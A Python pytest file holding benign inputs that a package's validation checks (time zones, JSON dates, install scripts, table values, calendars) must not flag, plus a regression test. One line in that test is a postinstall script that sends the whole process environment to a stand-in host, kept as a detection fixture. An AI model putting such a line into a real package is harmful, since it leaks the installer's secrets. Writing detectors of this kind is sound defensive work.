"""Benign inputs a reviewer gave the input checks (desk.checks, desk.readers.check_ics):
none of them may be flagged. Each was flagged once (6 of 20 files) and is kept here so the
false alarm does not come back. The faults the checks exist for stay in test_checks.py
and in the Trap Pack (03, 10, 16, 20)."""
import pytest

from desk.checks import (check_install_scripts, check_json_records, check_table_values, check_tables,
                         check_zones)
from desk.readers import check_ics

_BERLIN = ("BEGIN:VEVENT\nDTSTART;TZID=Europe/Berlin:20261210T100000\n"
           "DTEND;TZID=Europe/Berlin:20261210T120000\nEND:VEVENT")
_NY = _BERLIN.replace("Europe/Berlin", "America/New_York")


def _csv(text: str) -> list[list[str]]:
    return [r.split(",") for r in text.strip().split("\n")]


ZONES = [
    # a deadline the text states in UTC; 09:00 UTC is 10:00 in Berlin in December
    (_BERLIN, "Kickoff call. Please submit slides by 09:00 UTC the day before."),
    (_BERLIN, "We meet at 10:00 Paris time."),
    (_BERLIN.replace("Berlin", "Prague"), "10:00 Prague time"),
    (_NY, "Join at 10 am ET"),
    (_NY, "Join at 10 am ET; west coast folks that is 7 am PT"),
    (_BERLIN.replace("Europe/Berlin", "Asia/Kolkata"), "10:00 IST"),
]

JSON = [
    # a list of calls: their year and deadline lie ahead of the export by nature
    '{"exported_at":"2026-11-20","calls":[{"id":"c1","name":"ESA contest","year":2028,"deadline":"2028-03-01"},'
    '{"id":"c2","name":"NeurIPS comp","year":2027},{"id":"c3","name":"Grant","year":2029}]}',
    '[{"id":"a","title":"x","published":"2025-01-01"},{"id":"b","title":"y","published":"2026-05-01"}]',
    '[{"id":1,"edition":"2026","season_year":"2026/27"},{"id":2,"edition":"2027","season_year":"2027/28"}]',
    '[{"paper_id":"p1","source_id":"s1","year":2024},{"paper_id":"p2","source_id":"s1","year":2025},'
    '{"paper_id":"p3","source_id":"s2","year":2025}]',
]

INSTALL = [
    '  "prepare": "husky install",\n  "postinstall": "node scripts/fetch-binary.js https://github.com/x/releases"',
    '  "postinstall": "cross-env NODE_ENV=production node dl.js https://cdn.example.com/bin"',
    'Install: curl -H "Authorization: $GITHUB_TOKEN" https://api.github.com/repos/x',
    "Install: pip install desk, then set your API key from https://console.anthropic.com",
]

TABLES = [
    "date,description,amount_gbp,balance\n2026-11-01,Salary,2500.00,2600.00\n2026-11-02,Rent,-1200.00,1400.00\n"
    "2026-11-03,Refund,15.00,1415.00\n2026-11-04,Shop,-35.20,1379.80",
    "item,qty,price\nA,2,10.00\nB,1,5.00\nC,1,-5.00\nD,3,2.50",  # a discount row
    "time,sensor,temp_c\n2026-11-27T06:00:00,a,-18.2\n2026-11-27T06:05:00,a,-18.0\n"
    "2026-11-27T06:10:00,a,-17.9\n2026-11-27T06:15:00,a,-18.1",
    "round,opens,closes,prize_usd\nR1,2026-01-10,2026-02-10,1000\nR2,2026-03-01,2026-04-01,2000\n"
    "R3,2026-05-01,2026-06-01,99999\nR4,2026-07-01,2026-08-01,3000",  # a grand prize, not a placeholder
    "team,score_pct,visits\nA,95,10\nB,101,12\nC,88,9\nD,70,11",  # a score with a bonus
    "name,deadline,timezone\nX,2026-12-01T23:59:00,UTC\nY,2026-11-15T12:00:00,UTC\nZ,2027-01-10T17:00:00,UTC\n"
    "W,2027-02-01T17:00:00,UTC\nV,2027-03-01T17:00:00,UTC",
]

MD = ("| Stage | Date | Fee (EUR) |\n|---|---|---|\n| Early | 2026-12-01 | 50 |\n| Regular | 2027-01-01 | 80 |\n"
      "| Late | 2027-02-01 | 120 |\n| Student | 2027-02-01 | 0 |\n")
ICS = [
    "BEGIN:VEVENT\nDTSTART:20261210T100000Z\nDTEND:20261210T120000Z\nEND:VEVENT",
    "BEGIN:VEVENT\nDTSTART;VALUE=DATE:20261210\nDTEND;VALUE=DATE:20261211\nEND:VEVENT",
]


@pytest.mark.parametrize("ics,text", ZONES)
def test_benign_zones(ics, text):
    assert check_zones(ics, text) == []


@pytest.mark.parametrize("raw", JSON)
def test_benign_json(raw):
    assert check_json_records(raw) == []


@pytest.mark.parametrize("text", INSTALL)
def test_benign_install_lines(text):
    assert check_install_scripts(text) == []


@pytest.mark.parametrize("csv", TABLES)
def test_benign_tables(csv):
    assert check_table_values(_csv(csv)) == []


def test_benign_markdown_fee_table_and_calendars():
    assert check_tables(MD, MD, "md") == []
    for ics in ICS:
        assert check_ics(ics) == []


def test_the_checks_still_catch_what_disagrees_after_the_fixes():
    # a UTC time that is not the calendar's time is still a clash
    assert check_zones(_BERLIN, "Submit slides by 14:00 UTC.")
    # a date of something already done far after the export's own date
    assert check_json_records('{"exported_at":"2026-11-20","items":[{"id":"a","published":"2031-01-01"},'
                              '{"id":"b","published":"2025-01-01"}]}')
    # reading the environment and sending it out on install
    assert check_install_scripts('"postinstall": "node -e \\"fetch(\'https://x.example\','
                                 '{body:JSON.stringify(process.env)})\\""')
    # a negative price where nearly every row is positive, humidity above 100 %
    assert check_table_values(_csv("id,price\n1,4\n2,5\n3,4\n4,6\n5,5\n6,-4"))
    assert check_table_values(_csv("id,humidity_pct\n1,40\n2,45\n3,120\n4,50"))
